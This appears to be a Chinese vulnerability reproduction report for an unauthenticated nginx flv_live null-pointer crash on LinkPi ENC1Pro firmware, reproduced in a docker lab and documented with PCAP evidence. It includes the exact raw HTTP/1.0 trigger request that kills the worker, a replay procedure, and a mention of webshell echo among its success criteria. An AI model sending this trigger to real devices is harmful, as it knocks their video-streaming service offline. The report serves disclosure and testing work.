# VULN-flvlive-null-deref-dos —— LinkPi ENC1Pro 20260930 nginx `flv_live` 未认证空指针解引用（HTTP/1.0 无 Host 头 → nginx worker SIGSEGV，80 端口 HTTP 服务崩溃 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1Pro（SigmaStar SS928V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:f662a8664b4d4ad7fb7f1422afdf85b00df99f1068a6fc0f7595855aaa98298d`）
- 组件：nginx 1.22.1 + nginx-http-flv-module 1.2.4，`location /flv`（`flv_live on`）
- 根因：
  - nginx-http-flv-module 的 `flv_live` handler 在 **省略 Host 头**（HTTP/1.0）时对 `ngx_str_t` 空指针解引用（对应上游 CVE-2026-65982 报告的缺陷）。
  - `/usr/nginx/conf/web.conf` 默认启用 `location /flv { flv_live on; ... }`，且 rtmp 1935 默认监听。
- 触发：HTTP/1.0（无 Host）`GET /flv?port=1935&app=live`；worker 立即 SIGSEGV、连接无响应即断。
- 可观察现象（实测）：
  - 对照：带 Host 头、或 RTMP 端口未知/缺 app 参数时请求正常返回 500 且 worker 存活。
  - 触发：连接 0 字节即关闭（elapsed 0.00s）；预置的另一个 `flv_live` 长连接被同时切断（keeper recv=eof）。
  - master 约 1 秒内重启 worker（`/dashboard.php` 恢复 302）；重复触发再次切断新 keeper。
- 证据：`evidence/VULN-flvlive-null-deref-dos.pcap`（98 帧，sha256 `599b3c6d5fd361df70ca58ff3713852d1d127b285c86d0418b97ffbc407564e3`）、`poc/VULN-flvlive-null-deref-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：固件出厂 nginx 配置原样满足（`/usr/nginx/conf/nginx.conf` include rtmp.conf 与 web.conf；`service.json` nginx=true）。镜像 `entry.sh` 已按 `service.sh` 启动 nginx，无需额外容器内操作。
- 攻击者只需访问 80 端口，无需认证/会话/任何 header（恰恰是省略 Host 头）。
- 边界（影响定级）：nginx worker 由 master 自动拉起（实测约 1 s 内恢复）。单次请求造成单 worker 崩溃 + 该 worker 上所有在飞连接被切断（`worker_processes 1`），持续发请求可维持反复崩溃；这是 DoS 非 RCE，崩溃点是对 `ngx_str_t` 的空指针读，未发现内存破坏/信息泄露。
- 触发细节：必须带 `port=<已配置 rtmp 监听端口>`（=1935）与 `app=` 参数；否则 handler 先返回 500。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc1pro-20260930.zip`（195,911,509 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS928/rootfs/rootfs-enc1pro-20260930.zip`；
  需经代理下载）
  - zip sha256：`33b6d74832d04ce3d735d5e3091bbe3c5f85319f986b63e83a628c827a484529`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4272 chunks，395,106,396 字节）sha256：`eeb89235b833a55ff47804793314dc647088fe0bccde450b8c6af0c216dca952`
  - 解包：`python3 tools/sparse_to_raw.py fw/unz/rootfs.ext4 work/rootfs.raw`（raw 1000 MiB，sha256 `0475c6dbe15e6e9a0191a712b090d5d80e57b847a18826251094d0f8b5d7efd2`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`；`var/run/crond.reboot` 原 inode 模式 000，chmod 644 以便 docker build 读取）；
    包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，未放进镜像。
  - Web 文件核对：`/link/webflex`（499 个文件）与同批 ENC2V2（SS528V100）20260930 逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/usr/nginx/conf` 与同批 ENC2V2（SS528V100）逐字节一致（差异仅厂商残留 `.nginx_dev.conf.swp`）。
    `/link/shell` 与其仅 `init/chip.sh` 不同（本机 `load_ss928v100`）。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc1pro:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:f662a8664b4d4ad7fb7f1422afdf85b00df99f1068a6fc0f7595855aaa98298d`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与其他 LinkPi 20260930 固件的差异**（迁移对照用，对比同批 ENC2V2 SS528V100 与 ENC1）：
  1. 芯片 **SigmaStar SS928V100**（本批首个该芯片机型；同批 ENC2V2/ENC4 为 SS528V100、ENC4S/UVC2 为 SS524V100），
     **ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）与 `/usr/nginx/conf` 与同批 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28（php-fpm 二进制与 ENC2V2 逐字节一致）→ `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS928V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     SS928 版 Monitor 启动时经 `libLinkIO` 的 `memmap()` 打开 `/dev/mem`，失败即 SIGSEGV（容器无该设备，
     见 §3「本轮改动」用稀疏普通文件代替）；`VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor
     （基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、GSV2011、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、gdb、
     gs12170、mqtt、rtc、sls、frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 同批一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC1Pro`，model=`ENC1Pro`，chip=`SS928V100`，`gpio.type`=sysfs、
     `gpio.name`=`gpio0_0`、`gpio.mux`=空串、`gpio.index`=`0`；`interfaceV` 为 HDMI。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1pro_20260930 linkpi-enc1pro:20260930
PORT=$(docker port linkpi_enc1pro_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-flvlive-null-deref-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-flvlive-null-deref-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /dashboard.php` | 302 |  |
| 29 | `GET /flv?port=1936&app=live&stream=ctl` | 500 | 177 |
| 41 | `GET /flv?port=1935&app=live&stream=hold_42fbbb89` | 无响应（超时/挂起） |  |
| 49 | `GET /flv?port=1935&app=live&stream=keep_42fbbb89` | 无响应（超时/挂起） |  |
| 57 | `GET /flv?port=1935&app=live&stream=trig_42fbbb89` | 无响应（超时/挂起） |  |
| 71 | `GET /dashboard.php` | 302 |  |
| 83 | `GET /flv?port=1935&app=live&stream=keep_cb23297e` | 无响应（超时/挂起） |  |
| 89 | `GET /flv?port=1935&app=live&stream=trig_cb23297e` | 无响应（超时/挂起） |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：HTTP/1.0（不带 Host）请求 `/dashboard.php` → 302（无 Host 本身不触发崩溃）

```http
GET /dashboard.php HTTP/1.0
X-Repro-Nonce: RV-4272de377a3ee9e15a1bb599
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=d5ae7a6d177a153e1086adde0228a014; path=/
Location: /login.php
```

### 第 2 步：对照：`/flv?port=1936`（未监听的 rtmp 端口）→ 500，worker 存活

```http
GET /flv?port=1936&app=live&stream=ctl HTTP/1.0
X-Repro-Nonce: RV-4272de377a3ee9e15a1bb599
```

**关键响应**：

```http
HTTP/1.1 500 Internal Server Error
Content-Type: text/html

<html>
<head><title>500 Internal Server Error</title></head>
<body>
<center><h1>500 Internal Server Error</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：HTTP/1.0（不带 Host）请求 `/flv?port=1935&app=live&stream=trig_<tag>` → 连接被挂起/断开（worker 段错误）

```http
GET /flv?port=1935&app=live&stream=trig_42fbbb89 HTTP/1.0
X-Repro-Nonce: RV-4272de377a3ee9e15a1bb599
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

注：HTTP/1.0 不带 Host 是触发条件之一（PoC 的对照步说明带 Host 的 HTTP/1.1 请求不触发）；该请求没有 HTTP 响应，nginx worker 进程随即因 NULL 解引用退出，nginx master 重新拉起 worker。

### 第 4 步：验证：触发后 `GET /dashboard.php` → 仍 302（master 已重启 worker，服务恢复）

```http
GET /dashboard.php HTTP/1.1
Host: 192.168.1.20
Connection: close
X-Repro-Nonce: RV-4272de377a3ee9e15a1bb599
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=df2f43513afa6806d61850dca644ceef; path=/
Location: /login.php
```

注：PoC 在触发前打开一条 keep-alive 连接（hold），触发后该连接被断开；此处只列关键的三步。

## 5. 判定依据（证据）

- `evidence/VULN-flvlive-null-deref-dos.pcap`：**98 帧**；sha256 `599b3c6d5fd361df70ca58ff3713852d1d127b285c86d0418b97ffbc407564e3`
- nonce：`RV-4272de377a3ee9e15a1bb599`（MANIFEST 同名；PCAP 原始字节出现 **9** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57917`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: HTTP/1.0 (no Host) GET /dashboard.php -> 302 /login.php: resp[:80]=b'HTTP/1.1 302 Found\r\nServer: nginx/1.22.1\r\nDate: Sun, 20 Dec 2026 03:15:43 GMT\r\nC'` |
| PASS | `control: HTTP/1.1 with Host GET /dashboard.php -> 302 /login.php: resp[:80]=b'HTTP/1.1 302 Found\r\nServer: nginx/1.22.1\r\nDate: Sun, 20 Dec 2026 03:15:43 GMT\r\nC'` |
| PASS | `control: no-Host /flv with unknown rtmp port (1936) -> HTTP 500, worker alive: resp[:80]=b'HTTP/1.1 500 Internal Server Error\r\nServer: nginx/1.22.1\r\nDate: Sun, 20 Dec 2026' eof=True` |
| PASS | `control: /flv?port=1935&app=live with Host held open >=2s (no crash): state=open` |
| PASS | `keeper: pre-trigger flv_live connection held open: state=open` |
| PASS | `trigger: HTTP/1.0 no-Host /flv?port=1935&app=live -> closed with no HTTP response: bytes=0 eof=True elapsed=0.00s` |
| PASS | `verify: pre-existing held flv_live connection dropped (single worker died): keeper recv=eof` |
| PASS | `control: after trigger GET /dashboard.php -> 302 (master respawned worker): resp[:60]=b'HTTP/1.1 302 Found\r\nServer: nginx/1.22.1\r\nDate: Sun, 20 Dec '` |
| PASS | `repeat: second trigger closes with no response and drops a fresh keeper: keeper_before=open trigger_bytes=0 eof=True keeper_after=eof` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 同模块其他路径（`flv_live` 的其它参数组合）未穷举；上游 CVE-2026-65982 的完整描述未逐项比对。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-flvlive-null-deref-dos.md`
- 上游：CVE-2026-65982（nginx-http-flv-module flv_live 缺陷）。
